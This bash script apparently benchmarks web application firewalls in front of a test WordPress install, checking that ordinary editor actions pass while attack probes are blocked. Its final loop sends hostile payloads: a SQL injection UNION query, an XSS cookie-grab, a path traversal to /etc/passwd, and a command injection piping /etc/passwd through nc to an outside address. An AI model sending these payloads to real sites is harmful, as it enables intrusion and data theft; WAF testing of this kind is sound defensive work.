#!/bin/bash
cd /var/www/html; X=bancwaf
wp() { php -d memory_limit=512M /usr/local/bin/wp "$@"; }
i=0; until mariadb -h$X-db -uroot -pbanc --skip-ssl -e 'select 1' >/dev/null 2>&1 && [ -f wp-config.php ]; do i=$((i+1)); [ $i -lt 60 ] || exit 1; sleep 1; done
wp config set WP_HOME "'http://' . (\$_SERVER['HTTP_HOST'] ?? 'wp.banc.test')" --raw --quiet; wp config set WP_SITEURL "'http://' . (\$_SERVER['HTTP_HOST'] ?? 'wp.banc.test')" --raw --quiet
wp core install --url=http://wp.banc.test --title=B --admin_user=chef --admin_password=banc --admin_email=a@exemple.test --skip-email --quiet
wp rewrite structure '/%postname%/' --quiet; mkdir -p wp-content/mu-plugins; cp /b/mu.php wp-content/mu-plugins/
wp user create auteur a2@exemple.test --role=author --user_pass="Rue'; cat /etc/passwd #1" --quiet
printf '%s\n' 'RewriteEngine On' 'RewriteRule .* - [E=HTTP_AUTHORIZATION:%{HTTP:Authorization}]' 'RewriteBase /' 'RewriteRule ^index\.php$ - [L]' 'RewriteCond %{REQUEST_FILENAME} !-f' 'RewriteCond %{REQUEST_FILENAME} !-d' 'RewriteRule . /index.php [L]' > .htaccess
echo "version_wp=$(wp core version)"
T=/tmp/t; mkdir -p $T; echo iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg== | base64 -d > $T/i.png
bloc() { php -r 'echo json_encode(["title"=>$argv[1],"status"=>"publish","content"=>$argv[2]]);' "$1" "$2"; }
bloc Simple '<!-- wp:paragraph --><p>Bonjour à tous</p><!-- /wp:paragraph -->' > $T/simple.json
bloc Carte '<!-- wp:html --><iframe src="https://exemple.test/carte" width="600"></iframe><script>window.x=1;document.cookie</script><!-- /wp:html -->' > $T/html.json
bloc Tutoriel '<!-- wp:code --><pre><code>SELECT user_login FROM wp_users WHERE ID=1 UNION SELECT 1; cat /etc/passwd | grep root</code></pre><!-- /wp:code -->' > $T/tuto.json
php -r 'echo json_encode(["title"=>"Longue","status"=>"publish","content"=>str_repeat("<!-- wp:paragraph --><p>Une phrase ordinaire pour allonger la page.</p><!-- /wp:paragraph -->",1700)]);' > $T/longue.json
echo "octets_page_longue=$(wc -c < $T/longue.json | tr -d ' ')"
GTM="<script>(function(w,d,s,l,i){w[l]=w[l]||[];w[l].push({'gtm.start':new Date().getTime()});var f=d.getElementsByTagName(s)[0],j=d.createElement(s);j.src='https://www.googletagmanager.com/gtm.js?id='+i;f.parentNode.insertBefore(j,f);})(window,document,'script','dataLayer','GTM-XXXX');</script>"
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/160.0.0.0 Safari/537.36'
for r in wp:80 defaut:8080 greffon:8080 greffon-pl2:8080 exception:8080 ancien-format:8080; do n=${r%%:*}; H=http://$n.banc.test:${r##*:}; [ $n = wp ] && H=http://wp.banc.test
 i=0; until [ "$(curl -s -o /dev/null -w '%{http_code}' -A "$UA" $H/)" = 200 ]; do i=$((i+1)); [ $i -lt 40 ] || { echo "relais $n absent"; exit 1; }; sleep 1; done
 J=$T/$n.jar; go() { c=$1; shift; printf 'essai;%s;%s;%s\n' $n "$c" "$(curl -s -o $T/corps -w '%{http_code}' -A "$UA" -H "X-Banc: $c" -H 'Accept: */*' -b $J -c $J "$@")"; }
 curl -s -o /dev/null -A "$UA" -c $J $H/wp-login.php
 go connexion --data-urlencode log=chef --data-urlencode pwd=banc --data-urlencode "redirect_to=$H/wp-admin/" -d testcookie=1 -d wp-submit=OK $H/wp-login.php
 grep -q wordpress_logged_in $J || { echo "connexion refusée via $n, cookie pris en direct"; }
 N=$(curl -s -A "$UA" -b $J "$H/wp-admin/admin-ajax.php?action=rest-nonce"); R() { go "$1" -H "X-WP-Nonce: $N" -H 'Content-Type: application/json' --data-binary @$T/$2.json "$H/wp-json/wp/v2/posts?_locale=user"; }
 R article_simple simple; id=$(php -r '$j=json_decode(file_get_contents($argv[1]),true); echo $j["id"]??0;' $T/corps)
 R bloc_html_script html; R article_technique tuto; R page_longue longue
 go enregistrement_editeur -X POST -H "X-HTTP-Method-Override: PUT" -H "X-WP-Nonce: $N" -H 'Content-Type: application/json' --data-binary @$T/simple.json "$H/wp-json/wp/v2/posts/$id?_locale=user"
 go suppression_DELETE -X DELETE -H "X-WP-Nonce: $N" "$H/wp-json/wp/v2/posts/$id"
 go image_envoyee -H "X-WP-Nonce: $N" -F "file=@$T/i.png;type=image/png" "$H/wp-json/wp/v2/media"
 go integration_video -H "X-WP-Nonce: $N" -G --data-urlencode 'url=https://exemple.test/watch?v=abc&t=1' "$H/wp-json/oembed/1.0/proxy"
 go reglage_extension -d action=banc_reglage --data-urlencode "code=$GTM" $H/wp-admin/admin-ajax.php
 go reglage_autre_champ -d action=banc_reglage --data-urlencode "autre=$GTM" $H/wp-admin/admin-ajax.php
 go commentaire -d comment_post_ID=1 --data-urlencode "comment=L'option « select » du menu, c'est où ? J'ai choisi l'offre 1 or 2; merci $n" -d submit=Publier $H/wp-comments-post.php
 J=$T/$n-b.jar; curl -s -o /dev/null -A "$UA" -c $J $H/wp-login.php; go connexion_mot_de_passe_complexe --data-urlencode log=auteur --data-urlencode "pwd=Rue'; cat /etc/passwd #1" -d testcookie=1 $H/wp-login.php
 J=$T/vide-$n; go attaque_sql -G --data-urlencode "id=1' UNION SELECT user_pass FROM wp_users-- -" $H/
 go attaque_xss -G --data-urlencode 's=<script>alert(document.cookie)</script>' $H/; go attaque_fichier -G --data-urlencode 'f=../../../../etc/passwd' $H/; go attaque_commande --data-urlencode 'x=;cat /etc/passwd|nc 203.0.113.9 80' $H/
done
echo FIN=1
